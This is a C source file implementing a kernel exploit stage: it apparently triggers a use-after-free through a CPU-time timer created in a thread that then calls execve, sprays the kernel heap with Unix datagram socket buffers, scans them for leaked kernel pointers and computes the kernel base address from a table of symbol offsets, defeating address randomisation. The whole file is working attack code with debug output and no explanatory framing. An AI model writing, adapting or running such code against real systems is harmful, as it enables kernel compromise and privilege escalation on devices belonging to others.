#define _GNU_SOURCE
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/socket.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>
#include "text_offsets.h"

#define NSPK   32
#define L512   0xb0
#define L1K    0x140
#define ROUNDS 8
#define ROUNDS_OUTER 2
#define V      0x41
#define P(...) do { char _b[160]; int _n = snprintf(_b, sizeof _b, __VA_ARGS__); if (_n > 0) write(1, _b, _n < (int)sizeof _b ? _n : (int)sizeof _b); } while (0)

static int s5[NSPK][2], s1[NSPK][2];
static long g_scan;

static void onsig_die(int s)
{
	char b[24];
	int n = snprintf(b, sizeof b, "98260: SIGD %d\n", s);
	write(1, b, n);
	_exit(9);
}

static int spray_open(void)
{
	int i, v = 1 << 22;
	for (i = 0; i < NSPK; i++) {
		if (socketpair(AF_UNIX, SOCK_DGRAM, 0, s5[i]) < 0) return -1;
		if (socketpair(AF_UNIX, SOCK_DGRAM, 0, s1[i]) < 0) return -1;
		setsockopt(s5[i][0], SOL_SOCKET, SO_SNDBUF, &v, sizeof v);
		setsockopt(s1[i][0], SOL_SOCKET, SO_SNDBUF, &v, sizeof v);
		setsockopt(s5[i][1], SOL_SOCKET, SO_RCVBUF, &v, sizeof v);
		setsockopt(s1[i][1], SOL_SOCKET, SO_RCVBUF, &v, sizeof v);
	}
	return 0;
}

static void spray_put(void)
{
	unsigned char b[L1K];
	int i;
	memset(b, V, L1K);
	for (i = 0; i < NSPK; i++) {
		send(s5[i][0], b, L512, MSG_DONTWAIT);
		send(s1[i][0], b, L1K, MSG_DONTWAIT);
	}
}

static void drain(void)
{
	unsigned char b[L1K];
	int i;
	for (i = 0; i < NSPK; i++) {
		while (recv(s5[i][1], b, L1K, MSG_DONTWAIT) > 0) ;
		while (recv(s1[i][1], b, L1K, MSG_DONTWAIT) > 0) ;
	}
}

static int scan_one(int fd, unsigned char *out, int *off)
{
	unsigned char b[L1K];
	int n, k;
	while ((n = recv(fd, b, L1K, MSG_DONTWAIT)) > 0) {
		g_scan++;
		for (k = 0; k < n; k++)
			if (b[k] != V) { *off = k; memcpy(out, b, n); return n; }
	}
	return 0;
}

static void *thr(void *a)
{
	struct sigevent sev;
	struct itimerspec its;
	timer_t t;
	char *argv[] = { "df2", NULL };
	char *envp[] = { "DF2_UAF=1", NULL };

	(void)a;
	P("98260: child start\n");
	memset(&sev, 0, sizeof sev);
	sev.sigev_notify = SIGEV_NONE;
	memset(&its, 0, sizeof its);
	its.it_value.tv_sec = 3600;
	if (timer_create(CLOCK_THREAD_CPUTIME_ID, &sev, &t) == 0) {
		P("98260: child armed\n");
		timer_settime(t, 0, &its, NULL);
	} else {
		P("98260: child timer_create e=%d\n", errno);
	}
	P("98260: child exec\n");
	execve("/proc/self/exe", argv, envp);
	P("98260: child exec e=%d\n", errno);
	return NULL;
}

static void dump(unsigned char *out, int hl, int off)
{
	int st = off > 0x20 ? off - 0x20 : 0, en = off + 0x40, i, j, p;
	char line[96];
	if (en > hl) en = hl;
	for (i = st; i < en; i += 16) {
		p = snprintf(line, sizeof line, "  %03x:", i);
		for (j = 0; j < 16 && i + j < en; j++)
			p += snprintf(line + p, sizeof line - p, " %02x", out[i + j]);
		P("%s\n", line);
	}
}

static int one_round(int *hit, int *hitoff, unsigned char *out, int *hitlen)
{
	pid_t p;
	int i, r, n;

	drain();
	p = fork();
	if (p < 0) return -1;
	if (p == 0) {
		pthread_t th;
		if (pthread_create(&th, NULL, thr, NULL) != 0)
			P("98260: pthread_create %s\n", strerror(errno));
		else
			pthread_join(th, NULL);
		_exit(0);
	}
	usleep(400);
	for (r = 0; r < ROUNDS; r++) { spray_put(); usleep(300); }
	for (r = 0; r < 100; r++) {
		if (waitpid(p, NULL, WNOHANG) == p) break;
		usleep(10000);
	}
	kill(p, SIGKILL);
	waitpid(p, NULL, 0);

	g_scan = 0;
	for (i = 0; i < NSPK; i++) {
		n = scan_one(s5[i][1], out, hitoff);
		if (n) { *hit = i; *hitlen = n; return 1; }
		n = scan_one(s1[i][1], out, hitoff);
		if (n) { *hit = i + 1000; *hitlen = n; return 2; }
	}
	return 0;
}

uint64_t uaf_leak_base(void)
{
	unsigned char *out = malloc(L1K);
	uint64_t w, cand;
	int hit, hl, ho, i, r, o, rc;

	signal(SIGSYS, onsig_die);
	signal(SIGSEGV, onsig_die);
	signal(SIGBUS, onsig_die);
	P("98260: uaf v4 enter\n");
	if (!out) return 0;
	rc = spray_open();
	P("98260: spray %s\n", rc ? strerror(errno) : "ready");
	if (rc) return 0;

	for (r = 0; r < ROUNDS_OUTER; r++) {
		hit = -1; hl = 0; ho = 0;
		memset(out, 0, L1K);
		P("98260: round %d\n", r);
		o = one_round(&hit, &ho, out, &hl);
		if (o < 0) { P("98260: fork %s\n", strerror(errno)); break; }
		if (!o) { P("98260: r%d no hit scan=%ld\n", r, g_scan); continue; }
		P("98260: r%d HIT q=%d len=0x%x %s off=0x%x\n",
		  r, hit, hl, o == 1 ? "512" : "1k", ho);
		dump(out, hl, ho);
		for (i = 0; i < hl; i += 8) {
			memcpy(&w, out + i, 8);
			if ((w >> 40) != 0xffffff) continue;
			P("  ptr +0x%03x %016llx\n", i, (unsigned long long)w);
			for (o = 0; text_off[o].n; o++) {
				cand = w - text_off[o].off;
				if ((cand & 0x1fffff) || cand < 0xffffffc000000000ULL ||
				    cand > 0xffffffc0c0000000ULL) continue;
				P("98260: base cand %llx via %s\n",
				  (unsigned long long)cand, text_off[o].n);
				return cand;
			}
		}
	}
	P("98260: leak end\n");
	return 0;
}
